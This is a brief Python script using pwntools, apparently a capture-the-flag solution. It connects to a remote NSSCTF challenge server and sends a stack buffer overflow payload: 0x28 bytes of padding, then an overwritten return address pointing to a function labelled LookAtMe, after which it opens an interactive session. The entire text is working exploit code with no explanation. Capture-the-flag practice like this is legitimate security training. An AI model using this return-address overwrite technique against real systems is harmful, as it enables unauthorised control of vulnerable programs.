from pwn import *

context(log_level = 'debug')

q = remote("node4.anna.nssctf.cn", "21143")

# LookAtMe	.text	000000000040072C	00000018	00000008		R	.	.	.	.	.	B	.	.	.

payload = b'a' * (0x20 + 0x8) + p64(0x40072C)

q.sendline(payload)
q.interactive()
q.recvall()